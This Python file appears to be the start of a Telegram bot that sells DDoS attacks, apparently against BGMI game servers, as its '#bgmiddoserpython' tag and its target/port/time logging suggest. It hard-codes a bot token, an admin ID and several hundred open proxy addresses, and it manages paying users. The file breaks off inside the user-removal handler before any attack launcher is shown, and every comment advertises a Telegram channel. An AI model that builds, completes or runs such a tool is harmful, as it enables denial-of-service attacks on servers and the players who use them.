# Join :- @HAKUNA_OWNER #bgmiddoserpython

import telebot
import subprocess
import requests
import datetime
import os

# Join :- @HAKUNA_OWNER #from keep_alive import keep_alive
# Join :- @HAKUNA_OWNER #keep_alive()
# Join :- @HAKUNA_OWNER # insert your Telegram bot token here
bot = telebot.TeleBot('7281530272:AAHHitCNFmFDXlm6ue_v8DCxUUFo0tgcqeI')

# Join :- @HAKUNA_OWNER # Admin user IDs
admin_id = ["6029187731"]

# Join :- @HAKUNA_OWNER # File to store allowed user IDs
USER_FILE = "users.txt"

# Join :- @HAKUNA_OWNER # File to store command logs
LOG_FILE = "log.txt"


# Join :- @HAKUNA_OWNER # List of proxy addresses
PROXIES = [
"https://72.10.164.178:23981",
"https://107.180.90.88:4756",
"https://66.29.154.103:3128",
"https://199.127.176.139:64312",
"https://183.215.23.242:9091",
"https://50.62.183.223:80",
"https://72.10.164.178:18545",
"https://67.43.236.19:1993",
"https://72.10.164.178:1987",
"https://184.170.249.65:4145",
"https://72.10.160.174:16649",
"https://67.43.228.251:11597",
"https://103.190.179.27:80",
"https://221.6.139.190:9002",
"https://67.43.228.253:4131",
"https://158.255.77.169:80",
"https://67.43.236.21:18809",
"https://47.243.92.199:3128",
"https://67.43.227.227:24735",
"https://67.43.227.227:17399",
"https://67.43.227.227:7409",
"https://193.38.244.17:3128",
"https://110.74.195.239:51080",
"https://41.204.53.17:80",
"https://162.241.204.101:60526",
"https://117.74.65.207:443",
"https://31.43.63.70:4145",
"https://8.211.194.85:8008",
"https://162.241.46.6:34295",
"https://67.43.236.18:22363",
"https://116.202.192.57:60617",
"https://117.74.65.207:80",
"https://103.199.117.162:771",
"https://122.52.187.137:5678",
"https://67.43.228.253:25149",
"https://51.255.57.241:8080",
"https://20.233.44.207:80",
"https://109.236.83.153:8888",
"https://220.248.70.237:9002",
"https://189.43.42.96:80",
"https://85.215.64.49:80",
"https://141.98.153.86:80",
"https://43.134.1.40:3128",
"https://97.74.87.226:80",
"https://103.106.219.219:8080",
"https://72.10.160.91:8715",
"https://185.18.198.163:62753",
"https://31.145.154.138:9093",
"https://104.25.147.42:80",
"https://170.81.77.132:2222",
"https://147.45.73.176:8443",
"https://193.112.17.112:1080",
"https://61.129.2.212:8080",
"https://27.98.187.65:8080",
"https://103.147.30.65:3128",
"https://135.181.154.225:80",
"https://191.253.198.206:5678",
"https://139.59.1.14:8080",
"https://23.122.184.9:8888",
"https://119.148.54.78:1419",
"https://193.227.129.214:34681",
"https://14.243.42.60:1004",
"https://162.245.188.37:5996",
"https://212.83.143.118:48392",
"https://103.66.232.5:4145",
"https://166.0.235.3:61206",
"https://72.10.160.171:3807",
"https://36.226.245.240:80",
"https://170.238.112.71:8080",
"https://110.34.1.178:7777",
"https://157.100.52.178:999",
"https://157.66.84.30:8080",
"https://222.122.110.26:80",
"https://8.213.129.15:20000",
"https://103.172.35.50:8181",
"https://103.41.33.169:58080",
"https://189.240.60.169:9090",
"https://171.244.140.160:50049",
"https://77.242.30.9:8088",
"https://103.104.192.114:8080",
"https://121.200.48.58:8080",
"https://103.165.234.46:8080",
"https://103.138.70.130:3125",
"https://201.184.239.75:5678",
"https://5.8.240.90:4153",
"https://116.202.113.187:60935",
"https://65.108.207.6:80",
"https://116.202.113.187:60631",
"https://67.43.228.254:13103",
"https://137.66.47.158:80",
"https://188.165.49.152:80",
"https://172.191.74.198:8080",
"https://8.211.194.85:808",
"https://185.208.102.58:8080",
"https://41.204.53.21:80",
"https://116.202.192.57:60912",
"https://72.10.164.178:1433",
"https://178.48.68.61:18080",
"https://41.204.53.27:80",
"https://209.159.153.21:30325",
"https://67.43.228.253:8883",
"https://72.10.160.90:7411",
"https://87.98.148.98:80",
"https://41.85.8.233:8080",
"https://67.206.213.202:55555",
"https://45.76.226.242:9000",
"https://36.37.189.64:5678",
"https://193.227.129.212:27588",
"https://35.215.216.90:80",
"https://41.242.69.196:5678",
"https://217.26.67.57:3180",
"https://201.151.252.120:80",
"https://116.202.113.187:60846",
"https://107.189.8.240:8080",
"https://46.173.211.221:12880",
"https://103.141.148.62:5678",
"https://188.132.222.134:8080",
"https://3.47.138.36:80",
"https://43.133.59.220:3128",
"https://115.127.98.18:58080",
"https://119.18.146.171:5020",
"https://80.249.112.163:80",
"https://8.209.255.13:3128",
"https://103.169.129.4:1111",
"https://67.43.227.227:14381",
"https://72.10.160.173:31341",
"https://103.118.127.218:6969",
"https://179.189.48.253:8080",
"https://116.202.192.57:60722",
"https://129.226.193.16:3128",
"https://43.246.201.92:9080",
"https://72.10.160.90:20201",
"https://36.66.123.193:8989",
"https://67.43.227.228:7397",
"https://80.67.8.6:80",
"https://67.43.228.251:10997",
"https://222.127.67.204:8085",
"https://116.202.192.57:60659",
"https://8.221.141.88:8081",
"https://8.221.141.88:9098",
"https://189.240.60.168:9090",
"https://82.102.10.253:80",
"https://202.62.62.29:8080",
"https://103.155.197.209:8090",
"https://103.155.198.93:8181",
"https://148.72.140.24:30132",
"https://117.177.63.75:8118",
"https://144.126.216.57:80",
"https://38.188.178.1:999",
"https://131.153.187.5:30008",
"https://72.10.160.170:15745",
"https://142.171.102.136:3128",
"https://103.112.163.89:3125",
"https://116.202.113.187:60290",
"https://72.10.164.178:31249",
"https://67.43.227.229:4851",
"https://196.0.111.194:34638",
"https://38.41.5.85:999",
"https://51.255.57.241:80",
"https://119.47.90.43:8080",
"https://195.222.156.239:7788",
"https://192.141.12.70:8080",
"https://203.190.46.57:3128",
"https://67.43.228.250:6215",
"https://171.244.60.55:8080",
"https://132.255.50.126:3128",
"https://49.10.101.9:8888",
"https://72.10.160.93:31437",
"https://184.181.217.210:4145",
"https://143.0.243.80:8080",
"https://37.26.86.206:47464",
"https://67.43.236.20:32335",
"https://103.167.170.90:1111",
"https://72.10.164.178:22955",
"https://202.40.177.46:8080",
"https://189.240.60.164:9090",
"https://51.89.255.67:80",
"https://116.202.192.57:60894",
"https://172.96.10.20:60042",
"https://103.155.246.180:8081",
"https://34.87.84.105:80",
"https://170.84.146.176:8099",
"https://67.43.228.251:16573",
"https://67.43.236.20:22637",
"https://67.43.227.226:18579",
"https://67.43.228.252:19227",
"https://171.238.238.54:5010",
"https://63.143.57.116:80",
"https://148.72.140.24:10623",
"https://66.29.128.244:63003",
"https://190.7.138.78:8080",
"https://103.126.172.245:8080",
"https://103.166.159.183:8090",
"https://72.10.160.170:4653",
"https://106.14.91.83:8080",
"https://45.70.202.160:999",
"https://36.94.185.122:60080",
"https://72.10.160.90:15629",
"https://103.195.252.37:83",
"https://116.202.192.57:60203",
"https://116.202.192.57:60737",
"https://199.195.253.14:1080",
"https://72.10.160.90:10477",
"https://190.103.177.131:80",
"https://67.43.228.252:1491",
"https://192.9.237.224:3128",
"https://170.80.203.40:999",
"https://177.10.84.192:4145",
"https://137.184.106.236:11492",
"https://47.253.119.88:2817",
"https://72.10.160.173:15745",
"https://117.93.136.130:9002",
"https://45.92.177.60:8080",
"https://188.132.152.12:8080",
"https://160.22.6.140:8080",
"https://103.139.242.233:83",
"https://103.147.134.253:1111",
"https://190.61.41.163:999",
"https://72.10.160.171:29081",
"https://159.255.33.115:8888",
"https://183.162.197.197:8060",
"https://67.43.236.20:2901",
"https://47.241.43.44:7777",
"https://148.72.140.24:30102",
"https://49.48.95.22:8080",
"https://72.10.160.173:24395",
"https://67.43.227.227:32385",
"https://94.72.152.254:80",
"https://178.128.113.118:23128",
"https://103.156.15.119:8080",
"https://67.43.227.227:6367",
"https://201.65.173.180:8080",
"https://103.248.120.5:8080",
"https://116.202.192.57:60723",
"https://65.109.220.163:80",
"https://185.164.73.117:80",
"https://139.162.78.109:3128",
"https://124.83.73.240:8082",
"https://208.163.39.218:53281",
"https://60.242.169.0:80",
"https://67.43.236.19:27663",
"https://72.10.160.170:16245",
"https://67.43.228.253:29841",
"https://113.161.210.60:8080",
"https://178.255.44.60:43123",
"https://183.240.46.42:80",
"https://196.41.230.90:8080",
"https://72.10.164.178:26877",
"https://194.190.169.197:3701",
"https://47.251.74.38:8081",
"https://157.10.97.11:8080",
"https://67.43.236.19:16927",
"https://103.232.228.138:8080",
"https://201.144.25.10:8080",
"https://103.155.190.242:8080",
"https://14.139.211.59:3128",
"https://43.134.229.98:3128",
"https://111.48.126.9:8888",
"https://116.203.7.46:8080",
"https://67.43.236.21:27665",
"https://177.73.136.29:8080",
"https://119.15.86.30:8080",
"https://72.10.160.171:18303",
"https://103.56.157.223:8080",
"https://180.191.254.10:8081",
"https://67.43.227.226:11937",
"https://43.255.113.232:8083",
"https://206.84.96.13:8181",
"https://180.56.154.198:8080",
"https://38.45.44.94:999",
"https://72.10.164.178:8041",
"https://103.231.239.137:58080",
"https://67.43.236.20:3127",
"https://72.10.160.170:25717",
"https://45.32.244.63:80",
"https://72.10.160.170:25511",
"https://46.252.35.91:8080",
"https://190.61.61.210:999",
"https://180.191.23.221:8081",
"https://67.43.227.228:24735",
"https://177.234.227.215:999",
"https://62.210.15.199:80",
"https://119.47.90.221:8080",
"https://191.102.248.6:8085",
"https://66.96.233.62:8085",
"https://72.10.160.171:12323",
"https://103.169.149.254:1111",
"https://188.125.167.10:8080",
"https://182.253.66.148:8989",
"https://186.125.218.148:999",
"https://88.198.39.240:10013",
"https://181.78.75.84:999",
"https://72.10.164.178:10417",
"https://119.47.90.240:1111",
"https://45.77.48.243:80",
"https://68.183.189.168:8888",
"https://72.10.164.178:16901",
"https://180.211.161.110:8080",
"https://101.255.208.22:3127",
"https://124.205.141.242:3128",
"https://45.81.115.86:3128",
"https://36.134.91.82:8888",
"https://190.121.146.75:999",
"https://5.161.115.29:51111",
"https://168.194.226.178:4153",
"https://154.66.159.34:800",
"https://111.26.177.28:9091",
"https://23.82.137.157:80",
"https://94.75.76.10:8080",
"https://116.202.192.57:60977",
"https://143.42.66.91:80",
"https://175.139.251.236:8081",
"https://103.159.195.63:1080",
"https://103.156.233.171:3125",
"https://209.97.150.167:8080",
"https://103.149.195.9:32650",
"https://116.202.192.57:60301",
"https://162.144.32.209:32068",
"https://116.202.192.57:60538",
"https://67.43.227.227:4439",
"https://67.43.228.253:7853",
"https://119.188.93.251:81",
"https://72.10.160.173:18775",
"https://67.43.228.250:28211",
"https://175.103.38.194:7777",
"https://101.108.203.51:8080",
"https://89.211.191.65:8080",
"https://190.89.111.116:8080",
"https://103.218.24.67:58080",
"https://5.255.113.61:80",
"https://142.93.202.130:3128",
"https://80.93.179.245:3128",
"https://117.74.65.207:443",
"https://72.10.160.92:26061",
"https://23.147.112.74:8080",
"https://148.72.140.24:10618",
"https://103.125.18.17:8080",
"https://41.216.186.183:8181",
"https://38.41.53.144:9090",
"https://103.167.170.196:8080",
"https://67.43.228.251:3103",
"https://191.9.116.119:9010",
"https://116.202.192.57:60898",
"https://116.202.192.57:60504",
"https://192.169.205.131:9115",
"https://103.48.71.2:84",
"https://190.14.251.108:999",
"https://103.191.250.146:8083",
"https://116.202.192.57:60453",
"https://223.135.156.183:8080",
"https://67.43.228.253:6759",
"https://103.124.173.101:83",
"https://193.227.129.212:30127",
"https://103.133.26.107:8181",
"https://103.126.219.37:8080",
"https://182.253.38.179:3128",
"https://103.191.165.9:8080",
"https://168.195.102.12:4583",
"https://42.200.124.211:8080",
"https://103.123.168.202:3932",
"https://38.137.203.12:999",
"https://103.165.157.37:3125",
"https://160.86.242.23:8080",
"https://190.110.34.24:999",
"https://88.198.39.240:10026",
"https://103.88.90.129:8080",
"https://45.76.122.178:80",
"https://69.75.172.51:8080",
"https://23.247.136.245:80",
"https://146.196.120.15:8080",
"https://133.232.89.179:80",
"https://103.195.252.2:84",
"https://72.10.160.171:8289",
"https://95.216.208.103:8118",
"https://72.10.160.171:11435",
"https://46.246.1.106:3128",
"https://103.36.8.182:3125",
"https://103.147.247.81:8181",
"https://103.176.116.34:83",
"https://4.155.2.13:9443",
"https://72.10.160.90:11537",
"https://219.129.167.82:2222",
"https://177.234.194.226:999",
"https://212.252.71.9:8080",
"https://186.237.131.122:8080",
"https://147.45.137.174:3128",
"https://4.155.2.13:80",
"https://37.49.151.145:92",
"https://72.10.164.178:32367",
"https://162.19.107.209:3128",
"https://124.104.149.53:8081",
"https://188.166.197.129:3128",
"https://72.10.164.178:16235",
"https://157.66.251.130:3125",
"https://103.234.35.142:8090",
"https://103.169.186.151:3125",
"https://43.255.113.232:83",
"https://200.39.139.65:999",
"https://161.97.163.52:61912",
"https://85.117.63.37:8080",
"https://186.225.108.43:3128",
"https://182.106.3.135:38801",
"https://177.234.210.56:999",
"https://38.52.221.173:999",
"https://72.10.160.90:6557",
"https://112.198.179.42:8082",
"https://154.236.168.176:1981",
"https://185.203.220.18:8080",
"https://188.132.150.135:8080",
"https://116.202.192.57:60781",
"https://72.10.160.173:30117",
"https://67.43.236.20:10543",
"https://91.92.96.210:8080",
"https://193.227.129.212:23536",
"https://183.238.163.8:9002",
"https://38.252.223.114:999",
"https://67.43.227.226:12017",
"https://92.51.122.174:8080",
"https://8.130.71.75:8081",
"https://116.202.192.57:60637",
"https://122.54.105.109:8082",
"https://177.234.240.124:1993",
"https://67.43.227.226:4543",
"https://67.43.236.20:9089",
"https://185.216.27.145:80",
"https://119.18.149.110:5020",
"https://132.255.221.17:9500",
"https://201.222.83.146:999",
"https://72.10.160.173:20871",
"https://58.20.248.139:9002",
"https://153.101.67.170:9002",
"https://42.118.247.18:8080",
"https://109.86.182.203:3128",
"https://116.202.113.187:60618",
"https://116.106.105.208:1080",
"https://114.130.153.58:58080",
"https://200.24.159.158:999",
"https://88.198.39.240:10029",
"https://103.156.75.243:1080",
"https://177.234.223.29:999",
"https://103.160.184.155:8080",
"https://58.246.58.150:9002",
"https://190.14.249.174:999",
"https://38.180.190.65:8888",
"https://195.154.43.86:13092",
"https://121.236.236.38:8089",
"https://24.140.28.41:8091",
"https://103.101.99.45:8080",
"https://117.74.65.207:80",
"https://67.43.228.250:20389",
"https://47.252.11.233:80",
"https://72.10.164.178:23951",
"https://162.223.90.130:80",
"https://72.10.164.178:12491",
"https://51.75.126.150:48756",
"https://139.59.1.14:3128",
"https://189.240.60.171:9090",
"https://103.193.144.75:8080",
"https://31.47.58.37:80",
"https://45.188.156.121:8088",
"https://200.39.120.78:999",
"https://151.80.199.88:3128",
"https://38.156.72.201:8080",
"https://114.130.153.122:58080",
"https://49.48.107.186:8080",
"https://51.254.78.223:80",
"https://47.91.104.88:3128",
"https://41.59.90.171:80",
"https://157.66.16.48:8080",
"https://103.120.175.75:80",
"https://201.77.48.147:8080",
"https://218.164.27.49:8080",
"https://47.88.85.102:443",
"https://186.148.175.118:999",
"https://47.90.167.27:8080",
"https://177.74.117.126:39593",
"https://117.71.149.5:8089",
"https://103.123.64.234:3128",
"https://46.149.251.225:54486",
"https://72.10.160.91:1327",
"https://72.10.160.170:30677",
"https://213.233.177.134:80",
"https://67.43.227.226:7397",
"https://149.248.52.42:11414",
"https://72.10.160.91:28819",
"https://67.213.212.39:58241",
"https://191.97.6.149:999",
"https://187.111.144.102:8080",
"https://198.52.243.9:7777",
"https://159.203.61.169:3128",
"https://116.202.113.187:60195",
"https://92.205.108.94:62811",
"https://69.64.52.28:11496",
"https://58.64.12.11:8081",
"https://67.43.236.20:23983",
"https://72.10.160.173:26179",
"https://66.29.128.242:39573",
"https://67.43.227.227:6397",
"https://101.255.209.242:8080",
"https://202.179.184.69:8080",
"https://27.147.175.115:8080",
"https://43.134.68.153:3128",
"https://188.163.170.130:35578",
"https://178.63.180.104:3128",
"https://72.10.160.94:24027",
"https://198.199.86.11:8080",
"https://79.124.62.26:443",
"https://116.106.110.18:1080",
"https://103.151.246.54:7777",
"https://148.72.173.18:30221",
"https://103.180.118.138:1111",
"https://103.168.149.3:8181",
"https://72.10.160.90:15197",
"https://183.234.215.11:8443",
"https://116.202.192.57:60874",
"https://180.242.150.51:8080",
"https://103.194.172.130:8080",
"https://46.166.165.33:4001",
"https://72.10.160.90:17851",
"https://67.43.227.230:23855",
"https://170.238.200.50:999",
"https://116.202.192.57:60475",
"https://45.179.203.11:999",
"https://178.214.80.27:1981",
"https://67.43.228.253:31621",
"https://223.25.110.225:1080",
"https://47.89.184.18:3128",
"https://116.97.9.74:5101",
"https://167.249.29.218:999",
"https://102.68.137.1:80",
"https://88.198.39.240:10020",
"https://190.121.157.141:999",
"https://103.172.42.177:1111",
"https://121.37.109.196:8118",
"https://189.7.145.111:3128",
"https://200.194.21.244:8080",
"https://203.142.69.67:8080",
"https://92.205.110.118:17532",
"https://67.213.212.47:56318",
"https://51.79.170.92:80",
"https://103.82.26.77:1996",
"https://38.156.75.27:8080",
"https://152.170.67.208:25",
"https://118.193.58.234:19206",
"https://67.43.236.20:25381",
"https://200.174.198.86:8888",
"https://8.130.36.245:4006",
"https://206.179.196.3:80",
"https://103.94.122.110:4145",
"https://67.43.236.20:14561",
"https://103.164.117.186:3128",
"https://203.200.155.180:3128",
"https://72.10.160.92:5955",
"https://146.59.202.70:80",
"https://67.43.236.19:3127",
"https://72.10.164.178:16507",
"https://190.8.164.71:999",
"https://116.104.131.63:5012",
"https://27.147.131.122:8090",
"https://36.233.146.110:8081",
"https://190.121.143.129:999",
"https://103.211.107.230:8080",
"https://182.252.72.164:8082",
"https://54.39.163.156:3128",
"https://179.61.98.3:999",
"https://133.18.234.13:80",
"https://180.211.91.44:3125",
"https://181.78.95.49:999",
"https://210.101.56.74:8080",
"https://8.211.49.86:50070",
"https://235.73.29.21:8081",
"https://162.0.220.214:14263",
"https://200.125.169.194:999",
"https://103.147.85.3:8080",
"https://8.213.151.128:3128",
"https://103.178.42.23:8181",
"https://194.182.163.117:3128",
"https://15.235.153.57:8089",
"https://111.59.4.88:9002",
"https://47.251.43.115:33333",
"https://72.10.160.90:16053",
"https://203.110.145.82:63128",
"https://124.248.180.163:8080",
"https://5.143.79.169:8181",
"https://152.32.68.171:65535",
"https://103.188.168.3:32650",
"https://188.132.150.164:8080",
"https://103.154.230.129:8080",
"https://223.85.12.114:2222",
"https://103.172.0.13:8181",
"https://194.146.43.39:3128",
"https://103.170.227.11:83",
"https://157.254.53.50:80",
"https://45.70.202.161:999",
"https://212.110.188.204:34411",
"https://217.24.245.58:8079",
"https://103.160.184.158:8080",
"https://72.10.164.178:4857",
"https://116.236.189.93:29999",
"https://67.43.228.254:16385",
"https://41.204.53.20:80",
"https://45.71.195.141:8080",
"https://212.107.28.120:80",
"https://72.10.160.90:26389",
"https://72.10.160.93:14847",
"https://103.125.50.234:8080",
"https://148.72.140.24:30114",
"https://45.65.137.218:999",
"https://68.162.217.121:8080",
"https://221.231.13.198:1080",
"https://102.129.33.33:8080",
"https://116.202.192.57:60522",
"https://72.10.164.178:10911",
"https://67.43.228.253:29905",
"https://200.49.99.78:9991",
"https://45.179.201.129:999",
"https://67.43.227.227:12729",
"https://72.10.160.170:9063",
"https://72.10.164.178:14067",
"https://213.16.57.50:8080",
"https://171.6.78.165:8080",
"https://181.188.238.148:999",
"https://140.238.217.70:3128",
"https://102.135.157.33:12354",
"https://91.202.72.105:8080",
"https://18.231.173.187:3128",
"https://89.46.249.253:53018",
"https://91.92.155.207:3128",
"https://140.227.228.202:10101",
"https://145.239.54.185:80",
"https://207.230.8.75:999",
"https://103.112.45.46:8080",
"https://103.159.78.245:8080",
"https://154.73.111.133:1981",
"https://203.89.8.107:80",
"https://8.219.97.248:80",
"https://173.249.60.246:14344",
"https://116.202.192.57:60746",
"https://188.166.222.236:3128",
"https://75.119.129.192:3128",
"https://181.204.81.178:999",
"https://103.146.185.140:1111",
"https://88.198.39.240:10022",
"https://103.162.63.163:8080",
"https://51.210.54.186:80",
"https://27.54.71.231:8080",
"https://116.202.113.187:60553",
"https://41.60.238.60:8080",
"https://103.166.158.213:8080",
"https://72.10.160.90:16217",
"https://189.240.60.166:9090",
"https://103.158.250.38:3125",
"https://223.25.110.104:8090",
"https://198.49.68.80:80",
"https://72.10.160.90:17345",
"https://39.62.5.240:8080",
"https://1.0.170.50:8080",
"https://72.10.164.178:6855",
"https://20.13.148.109:8080",
"https://200.54.22.74:80",
"https://199.116.62.148:9999",
"https://147.28.155.20:10075",
"https://67.43.236.18:31357",
"https://130.162.148.105:8080",
"https://67.43.227.228:23571",
"https://47.237.92.86:4916",
"https://67.213.212.49:58539",
"https://115.124.64.74:8080",
"https://77.236.209.236:8080",
"https://103.41.35.153:58080",
"https://117.54.114.101:80",
"https://13.103.198.233:80",
"https://186.216.195.29:4153",
"https://185.118.153.110:8080",
"https://67.43.228.251:24697",
"https://202.180.20.114:1080",
"https://14.241.80.61:8080",
"https://103.120.146.32:5678",
"https://208.109.14.49:6426",
"https://190.95.202.210:999",
"https://173.209.51.254:8081",
"https://191.102.248.42:4153",
"https://219.131.196.122:80",
"https://185.215.54.66:3629",
"https://212.83.137.142:18951",
"https://168.227.158.25:4145",
"https://177.104.87.23:5678",
"https://55.137.207.82:8081",
"https://103.189.116.131:7777",
"https://186.96.97.203:999",
"https://157.245.52.61:8080",
"https://93.116.57.4:4153",
"https://67.213.210.175:53251",
"https://117.54.114.96:80",
"https://67.43.228.253:17939",
"https://77.238.79.111:5678",
"https://103.166.158.33:8080",
"https://117.54.114.99:80",
"https://103.39.51.73:8080",
"https://103.153.142.18:8080",
"https://103.123.120.121:8080",
"https://116.232.107.171:4145",
"https://185.49.170.20:43626",
"https://103.28.114.157:66",
"https://159.192.142.24:5678",
"https://187.17.232.6:8089",
"https://72.49.49.11:31034",
"https://184.178.172.14:4145",
"https://171.228.130.87:23136",
"https://67.43.236.20:9809",
"https://218.91.79.36:8888",
"https://165.225.214.117:9400",
"https://103.76.149.67:8080",
"https://211.20.202.208:8081",
"https://38.83.108.90:5678",
"https://103.118.175.200:3127",
"https://204.44.69.155:6408",
"https://167.114.80.133:30028",
"https://201.91.82.155:3128",
"https://10.137.78.66:80",
"https://136.226.233.89:9400",
"https://146.70.40.94:10895",
"https://197.255.125.12:80",
"https://213.87.245.188:1080",
"https://67.213.212.52:60553",
"https://202.131.235.138:4153",
"https://166.62.35.102:44446",
"https://51.83.116.5:37484",
"https://213.74.223.72:4153",
"https://103.59.163.130:32650",
"https://118.174.232.92:45759",
"https://72.10.160.90:23899",
"https://177.87.191.12:3389",
"https://186.3.97.45:999",
"https://136.226.232.203:10063",
"https://136.226.252.85:9401",
"https://103.253.153.242:41762",
"https://202.180.54.211:8080",
"https://168.227.158.85:4145",
"https://69.61.200.104:36181",
"https://165.225.216.156:9443",
"https://176.121.1.163:8989",
"https://95.163.235.117:3128",
"https://132.44.91.151:1080",
"https://103.152.116.82:8080",
"https://27.77.148.85:10004",
"https://81.86.66.183:80",
"https://159.192.97.129:5678",
"https://8.213.128.6:82",
"https://184.168.121.153:19825",
"https://31.207.47.30:11449", 
"https://67.213.210.175:52916", 
"https://110.138.169.241:8080", 
"https://168.227.158.33:4145", 
"https://122.185.198.242:7999", 
"https://155.126.176.23:11025", 
"https://72.195.114.169:4145", 
"https://166.0.235.138:5459", 
"https://43.131.226.104:20357", 
"https://103.63.26.226:1111", 
"https://112.78.40.210:8080", 
"https://51.68.164.77:13938", 
"https://177.152.10.254:4153", 
"https://87.117.8.32:3629", 
"https://64.156.57.46:80", 
"https://178.115.253.35:8080", 
"https://198.111.211.21:8080", 
"https://85.17.107.85:2248", 
"https://49.254.73.199:10385", 
"https://185.65.254.161:8081", 
"https://103.47.52.75:8117", 
"https://167.99.36.151:12181", 
"https://103.166.39.233:3629", 
"https://37.139.3.59:3128", 
"https://34.254.107.230:80", 
"https://130.51.180.134:37812", 
"https://148.72.177.90:28106", 
"https://195.154.43.86:17392", 
"https://147.45.71.77:8080", 
"https://154.73.28.253:8080", 
"https://185.78.16.76:5678", 
"https://162.214.225.223:58351", 
"https://23.105.170.35:41978", 
"https://88.151.190.251:37540", 
"https://178.215.163.218:4145", 
"https://91.103.253.144:3128", 
"https://103.83.18.149:8080", 
"https://191.49.163.135:443", 
"https://192.111.129.145:16894", 
"https://38.154.92.210:8800", 
"https://103.171.244.44:8088", 
"https://203.96.177.211:23138", 
"https://195.225.49.138:55774", 
"https://198.8.84.3:4145", 
"https://139.177.148.236:92", 
"https://182.253.42.148:8082", 
"https://36.95.245.81:5678", 
"https://194.233.79.104:53426", 
"https://199.188.93.54:8000", 
"https://76.30.203.160:8085", 
"https://115.203.227.116:9000", 
"https://210.13.105.175:80", 
"https://68.1.210.189:4145", 
"https://8.211.49.86:9080", 
"https://109.169.139.209:7788", 
"https://184.168.121.153:37278", 
"https://107.172.142.108:65436", 
"https://72.10.160.90:24215", 
"https://184.181.217.194:4145", 
"https://115.85.74.114:5678", 
"https://218.29.82.182:3128", 
"https://67.43.228.253:2423", 
"https://142.54.236.97:4145", 
"https://172.78.178.143:43980", 
"https://203.96.177.211:55005", 
"https://177.128.115.208:999", 
"https://189.50.165.135:8080", 
"https://147.182.194.76:55018", 
"https://41.190.57.66:5678", 
"https://212.102.47.38:80", 
"https://184.178.172.25:15291", 
"https://103.155.20.61:8082", 
"https://185.130.105.109:10922", 
"https://43.159.28.112:19536", 
"https://67.43.236.20:9397", 
"https://173.130.238.186:8081", 
"https://98.188.47.150:4145", 
"https://103.30.0.249:4145", 
"https://211.217.155.89:8081", 
"https://51.75.126.150:11289", 
"https://138.197.112.162:80", 
"https://154.73.28.161:8080", 
"https://103.28.148.187:8080", 
"https://91.221.177.40:80", 
"https://38.188.203.9:8080", 
"https://34.124.190.108:8080", 
"https://60.94.78.81:3128", 
"https://117.54.114.97:80", 
"https://103.105.79.69:1080", 
"https://103.158.253.32:5678", 
"https://102.132.42.180:8080", 
"https://124.106.12.138:8080", 
"https://177.11.190.84:8080", 
"https://109.120.222.90:1080", 
"https://66.42.224.229:41679", 
"https://89.111.105.93:41258", 
"https://70.166.167.55:57745", 
"https://111.68.127.170:4153", 
"https://181.209.82.154:14888", 
"https://19.5.201.235:8081", 
"https://103.82.233.2:1089", 
"https://67.213.210.60:20265", 
"https://185.242.84.22:3128", 
"https://45.221.195.250:8080", 
"https://154.205.152.96:9000", 
"https://47.90.149.238:8081", 
"https://72.167.54.228:6733", 
"https://74.119.147.209:4145", 
"https://91.247.92.63:5678", 
"https://27.70.215.239:5106", 
"https://207.55.240.19:63712", 
"https://190.61.101.95:8080", 
"https://113.161.145.229:4153", 
"https://103.124.139.212:1080", 
"https://166.62.88.163:45842", 
"https://103.127.97.187:3128", 
"https://148.72.211.168:43686", 
"https://138.121.32.182:51372", 
"https://51.158.72.165:16379", 
"https://91.147.235.99:4145", 
"https://185.73.206.205:32418", 
"https://162.210.192.135:20242", 
"https://223.156.72.36:38801", 
"https://41.209.60.115:8082", 
"https://181.57.225.166:3629", 
"https://171.221.240.17:10800", 
"https://187.102.78.181:4145", 
"https://91.103.208.101:1080", 
"https://93.190.138.45:12560", 
"https://8.130.39.117:8899", 
"https://103.113.3.186:4145", 
"https://103.172.17.51:8080", 
"https://104.143.251.32:6294", 
"https://125.164.230.72:3128", 
"https://72.10.164.178:28789", 
"https://93.190.137.104:37235", 


    # Join :- @HAKUNA_OWNER # Add more proxy addresses as needed
]

def read_users():
    try:
        with open(USER_FILE, "r") as file:
            return file.read().splitlines()
    except FileNotFoundError:
        return []

# Join :- @HAKUNA_OWNER # Function to read free user IDs and their credits from the file
def read_free_users():
    try:
        with open(FREE_USER_FILE, "r") as file:
            lines = file.read().splitlines()
            for line in lines:
                if line.strip():  # Join :- @HAKUNA_OWNER # Check if line is not empty
                    user_info = line.split()
                    if len(user_info) == 2:
                        user_id, credits = user_info
                        free_user_credits[user_id] = int(credits)
                    else:
                        print(f"Ignoring invalid line in free user file: {line}")
    except FileNotFoundError:
        pass

allowed_user_ids = read_users()

# Join :- @HAKUNA_OWNER # Function to log command to the file
def log_command(user_id, target, port, time):
    user_info = bot.get_chat(user_id)
    if user_info.username:
        username = "@" + user_info.username
    else:
        username = f"UserID: {user_id}"
    
    with open(LOG_FILE, "a") as file:  # Join :- @HAKUNA_OWNER # Open in "append" mode
        file.write(f"Username: {username}\nTarget: {target}\nPort: {port}\nTime: {time}\n\n")


# Join :- @HAKUNA_OWNER # Function to clear logs
def clear_logs():
    try:
        with open(LOG_FILE, "r+") as file:
            if file.read() == "":
                response = "Logs are already cleared. No data found ."
            else:
                file.truncate(0)
                response = "Logs cleared successfully ✅"
    except FileNotFoundError:
        response = "No logs found to clear."
    return response

# Join :- @HAKUNA_OWNER # Function to record command logs
def record_command_logs(user_id, command, target=None, port=None, time=None):
    log_entry = f"UserID: {user_id} | Time: {datetime.datetime.now()} | Command: {command}"
    if target:
        log_entry += f" | Target: {target}"
    if port:
        log_entry += f" | Port: {port}"
    if time:
        log_entry += f" | Time: {time}"
    
    with open(LOG_FILE, "a") as file:
        file.write(log_entry + "\n")

@bot.message_handler(content_types=['error'])
def welcome_start(message):
    response = "Welcome to our chat!"
    try:
        bot.reply_to(message, response)
    except telebot.apihelper.ApiTelegramException as e:
        if e.error_code == 400 and e.description == 'Bad Request: message to be replied not found':
            print(f"Error: Message to be replied not found. Skipping...")
        else:
            raise

@bot.message_handler(commands=['add'])
def add_user(message):
    user_id = str(message.chat.id)
    if user_id in admin_id:
        command = message.text.split()
        if len(command) > 1:
            user_to_add = command[1]
            if user_to_add not in allowed_user_ids:
                allowed_user_ids.append(user_to_add)
                with open(USER_FILE, "a") as file:
                    file.write(f"{user_to_add}\n")
                response = f"User {user_to_add} Added Successfully 👍."
            else:
                response = "User already exists 🤦‍♂️."
        else:
            response = "Please specify a user ID to add 😒."
    else:
        response = "ONLY OWNER CAN USE."

    bot.reply_to(message, response)



@bot.message_handler(commands=['remove'])
def remove_user(message):
    user_id = str(message.chat.id)
    if user_id in admin_id:
        command = message.text.split()
        if len(command) > 1:
            user_to_remove = command[1]
